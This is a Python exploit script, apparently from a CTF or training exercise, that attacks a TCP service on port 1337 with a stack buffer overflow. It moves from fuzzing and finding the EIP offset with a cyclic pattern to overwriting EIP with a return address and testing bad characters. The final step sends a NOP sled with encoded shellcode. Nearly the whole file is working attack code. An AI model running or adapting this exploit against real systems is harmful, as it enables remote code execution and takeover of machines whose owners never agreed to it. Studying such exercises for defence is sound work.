#GS2
import socket, time, struct
# from struct import pack

ip = "127.0.0.1" #"68.183.203.45"
porta = 1337
offset = 535
buffer = b"A" * offset
eip = struct.pack("<L", 0x625012E8) #b"BBBB" 

def conexao(payload):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip, porta))
    time.sleep(1)
    s.send(payload)
    s.close()

def fuzz():
    #print(b"A" * 2500)
    try:
        for i in range(0,10000, 500):
            buffer = b"A" * i
            print("Fuzzing %s bytes" % i)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip, porta))
            time.sleep(1)
            s.send(buffer)
            breakpoint()
            s.close()
    except:
        print("não foi")
#erc pattern c 1000

def eip_offset():
    payload = bytes(
    "Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac"

    "9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8"

    "Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7A"

    "i8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al"

    "7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6"

    "Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5A"

    "r6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au"

    "5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4"

    "Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3B"

    "a4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd"

    "3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2"

    "Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2B","utf-8")
    print(payload)
    conexao(payload)


def eip_control():
    payload = buffer + eip

    print(payload)
    conexao(payload)

def bad_chars():
    all_chars = bytes ([
        0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
        0x08, 0x0A, 0x0B, 0x0C, 0x0E, 0x0F,
        0x10, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
        0x18, 0x19, 0x1A, 0x1B, 0x1C, 0x1D, 0x1E, 0x1F,
        0x21, 0x22, 0x23, 0x24, 0x25, 0x27,
        0x28, 0x29, 0x2A, 0x2B, 0x2C, 0x2D,
        0x30, 0x31, 0x32, 0x33, 0x34, 0x35, 0x36, 0x37,
        0x38, 0x39, 0x3A, 0x3B, 0x3C,
        0x40, 0x41, 0x42, 0x43, 0x44, 0x45, 0x46, 0x47,
        0x48, 0x49, 0x4A, 0x4B, 0x4C, 0x4D, 0x4E, 0x4F,
        0x50, 0x51, 0x52, 0x53, 0x54, 0x55, 0x56, 0x57,
        0x58, 0x59, 0x5A, 0x5B, 0x5D, 0x5E, 0x5F,
        0x60, 0x61, 0x62, 0x63, 0x64, 0x65, 0x66, 0x67,
        0x68, 0x69, 0x6A, 0x6B, 0x6C, 0x6D, 0x6E, 0x6F,
        0x70, 0x71, 0x72, 0x73, 0x74, 0x75, 0x76, 0x77,
        0x78, 0x79, 0x7A, 0x7B, 0x7C, 0x7D, 0x7E, 0x7F,
        0x80, 0x81, 0x82, 0x83, 0x84, 0x85, 0x86, 0x87,
        0x88, 0x89, 0x8A, 0x8B, 0x8C, 0x8D, 0x8E, 0x8F,
        0x90, 0x91, 0x92, 0x93, 0x94, 0x95, 0x96, 0x97,
        0x98, 0x99, 0x9A, 0x9B, 0x9C, 0x9D, 0x9E, 0x9F,
        0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5, 0xA6, 0xA7,
        0xA8, 0xA9, 0xAA, 0xAC, 0xAD, 0xAE, 0xAF,
        0xB0, 0xB1, 0xB2, 0xB3, 0xB4, 0xB5, 0xB6, 0xB7,
        0xB8, 0xB9, 0xBA, 0xBB, 0xBC, 0xBD, 0xBE, 0xBF,
        0xC0, 0xC1, 0xC2, 0xC3, 0xC4, 0xC5, 0xC6, 0xC7,
        0xC8, 0xC9, 0xCA, 0xCB, 0xCC, 0xCD, 0xCE, 0xCF,
        0xD0, 0xD1, 0xD2, 0xD3, 0xD4, 0xD5, 0xD6, 0xD7,
        0xD8, 0xD9, 0xDA, 0xDB, 0xDC, 0xDE, 0xDF,
        0xE0, 0xE1, 0xE2, 0xE3, 0xE4, 0xE5, 0xE6, 0xE7,
        0xE8, 0xE9, 0xEA, 0xEB, 0xEC, 0xED, 0xEE, 0xEF,
        0xF0, 0xF1, 0xF2, 0xF3, 0xF4, 0xF5, 0xF6, 0xF7,
        0xF8, 0xF9, 0xFA, 0xFB, 0xFC, 0xFD, 0xFE, 0xFF
    ])

    payload = buffer + eip + all_chars

    print(payload)
    conexao(payload)

def exploit():
    buf =  b""
    buf += b"\x31\xc9\x83\xe9\xaf\xe8\xff\xff\xff\xff\xc0\x5e"
    buf += b"\x81\x76\x0e\xf7\xac\x25\xbf\x83\xee\xfc\xe2\xf4"
    buf += b"\x0b\x44\xa7\xbf\xf7\xac\x45\x36\x12\x9d\xe5\xdb"
    buf += b"\x7c\xfc\x15\x34\xa5\xa0\xae\xed\xe3\x27\x57\x97"
    buf += b"\xf8\x1b\x6f\x99\xc6\x53\x89\x83\x96\xd0\x27\x93"
    buf += b"\xd7\x6d\xea\xb2\xf6\x6b\xc7\x4d\xa5\xfb\xae\xed"
    buf += b"\xe7\x27\x6f\x83\x7c\xe0\x34\xc7\x14\xe4\x24\x6e"
    buf += b"\xa6\x27\x7c\x9f\xf6\x7f\xae\xf6\xef\x4f\x1f\xf6"
    buf += b"\x7c\x98\xae\xbe\x21\x9d\xda\x13\x36\x63\x28\xbe"
    buf += b"\x30\x94\xc5\xca\x01\xaf\x58\x47\xcc\xd1\x01\xca"
    buf += b"\x13\xf4\xae\xe7\xd3\xad\xf6\xd9\x7c\xa0\x6e\x34"
    buf += b"\xaf\xb0\x24\x6c\x7c\xa8\xae\xbe\x27\x25\x61\x9b"
    buf += b"\xd3\xf7\x7e\xde\xae\xf6\x74\x40\x17\xf3\x7a\xe5"
    buf += b"\x7c\xbe\xce\x32\xaa\xc4\x16\x8d\xf7\xac\x4d\xc8"
    buf += b"\x84\x9e\x7a\xeb\x9f\xe0\x52\x99\xf0\x53\xf0\x07"
    buf += b"\x67\xad\x25\xbf\xde\x68\x71\xef\x9f\x85\xa5\xd4"
    buf += b"\xf7\x53\xf0\xef\xa7\xfc\x75\xff\xa7\xec\x75\xd7"
    buf += b"\x1d\xa3\xfa\x5f\x08\x79\xb2\xd5\xf2\xc4\x13\x70"
    buf += b"\xd2\xaf\x4d\xbd\xf7\x82\x44\x36\x11\xc6\x35\xe9"
    buf += b"\xa0\xc4\xbc\x1a\x83\xcd\xda\x6a\x72\x6c\x51\xb3"
    buf += b"\x08\xe2\x2d\xca\x1b\xc4\xd5\x0a\x55\xfa\xda\x6a"
    buf += b"\x9f\xcf\x48\xdb\xf7\x25\xc6\xe8\xa0\xfb\x14\x49"
    buf += b"\x9d\xbe\x7c\xe9\x15\x51\x43\x78\xb3\x88\x19\xbe"
    buf += b"\xf6\x21\x61\x9b\xe7\x6a\x25\xfb\xa3\xfc\x73\xe9"
    buf += b"\xa1\xea\x73\xf1\xa1\xfa\x76\xe9\x9f\xd5\xe9\x80"
    buf += b"\x71\x53\xf0\x36\x17\xe2\x73\xf9\x08\x9c\x4d\xb7"
    buf += b"\x70\xb1\x45\x40\x22\x17\xd5\x0a\x55\xfa\x4d\x19"
    buf += b"\x62\x11\xb8\x40\x22\x90\x23\xc3\xfd\x2c\xde\x5f"
    buf += b"\x82\xa9\x9e\xf8\xe4\xde\x4a\xd5\xf7\xff\xda\x6a"



    nop = b"\x90" * 16
    payload = buffer + eip + nop + buf
    conexao(payload)
    print(payload)

#fuzz()
#eip_offset()
#eip_control()
#bad_chars()
exploit()